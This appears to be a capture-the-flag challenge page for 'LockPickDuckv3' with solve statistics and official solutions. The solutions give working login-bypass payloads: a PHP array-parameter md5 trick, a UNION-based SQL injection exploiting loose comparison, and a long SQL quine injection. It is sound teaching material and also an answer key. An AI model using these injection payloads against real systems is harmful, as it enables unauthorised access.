### Summary
Injection Polyglot again 

### Info

[Source code](../tree/master/2020/LockPickDuckv3)

* Secondary division
  * Flag 1: 7 / 81
  * Flag 2: 2 / 81
  * Flag 3: 1 / 81
  * Flag 4: 0 / 81
* Tertiary division
  * Flag 1: 23 / 75
  * Flag 2: 17 / 75
  * Flag 3: 7 / 75
  * Flag 4: 1 / 75

### Official Solution
<details><summary>Part 1 & 2</summary>

`?user&pass[]`

* md5 an array is always great for ctf
* empty record with empty username is also cool (well usually it would be empty password)
</details>
<details><summary>Part 3</summary>

`?user=' UNION SELECT 0--&pass`

* In php7, integer 0 is still loosely equal to arbitrary non-numeric string like "php"
  * which spoils the challenge(?)
  * originally I want to leverage some magic hashes like `0e215962017` but it looks redundant now
  * how to solve in php8 is left as an exercise for the readers (you can use part4 solution anyway)
</details>
<details><summary>Part 4</summary>

`?user=' UNION SELECT X FROM(SELECT RANDOM(),""X UNION SELECT RANDOM(),"d41d8cd98f00b204e9800998ecf8427e" UNION SELECT RANDOM(),REPLACE(Z,CHAR(33),'''')||Z||'''Z)ORDER BY 1 LIMIT 1)Y--' FROM(SELECT'! UNION SELECT X FROM(SELECT RANDOM(),""X UNION SELECT RANDOM(),"d41d8cd98f00b204e9800998ecf8427e" UNION SELECT RANDOM(),REPLACE(Z,CHAR(33),!!!!)||Z||!!!Z)ORDER BY 1 LIMIT 1)Y--! FROM(SELECT!'Z)ORDER BY 1 LIMIT 1)Y--&pass`

* random(md5(""),"",quine)
</details>

### Write-ups
https://hackmd.io/@hoifanrd/SkIY868tD